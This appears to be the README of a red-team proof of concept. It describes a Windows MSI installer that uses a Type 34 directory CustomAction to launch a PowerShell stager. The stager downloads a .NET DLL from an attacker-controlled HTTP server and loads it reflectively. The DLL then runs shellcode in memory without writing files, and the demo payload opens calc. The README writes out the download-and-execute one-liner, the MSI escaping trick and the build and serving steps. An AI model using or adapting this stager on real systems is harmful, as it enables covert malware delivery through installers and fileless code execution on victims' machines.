# POC 3 - PowerShell Stager via Directory CustomAction

MSI runs a PowerShell one-liner that downloads a .NET DLL from an attacker-controlled HTTP server, loads it reflectively, and executes shellcode in memory.

## How it works

1. `build.ps1` compiles a CreateThread .NET DLL using `generateLoader.py` and places it in `www/`
2. The WXS contains a Type 34 CustomAction (`Directory` + `ExeCommand`) that launches PowerShell
3. The PowerShell stager does: `[Reflection.Assembly]::Load((New-Object Net.WebClient).DownloadData('http://host:port/loader.dll'))` then calls `Execute()`
4. The .NET DLL allocates memory, copies shellcode, marks it executable, and runs it via `CreateThread` - calc appears
5. No files are dropped to disk - the DLL lives only in memory

## Key WXS elements

- `<CustomAction>` Type 34 (`Directory` + `ExeCommand`) - runs `powershell.exe` from an existing directory
- `Return="asyncNoWait"` - MSI fires the stager and moves on
- MSI bracket escaping: `[\[]Reflection.Assembly[\]]` to prevent MSI property expansion

## Prerequisites

Start the HTTP server before installing: `start-server.bat` (or `py -m http.server 8000` from `www/`)

## Files

- `src/poc-3-post-actions.wxs` - WiX template with `%%STAGER_HOST%%` / `%%STAGER_PORT%%` placeholders
- `build.ps1` - builds DLL into `www/`, stamps stager URL, compiles MSI
- `run.bat` / `cleanup.bat` - install / uninstall
- `start-server.bat` - launches Python HTTP server on port 8000
- `www/` - serves `loader.dll`
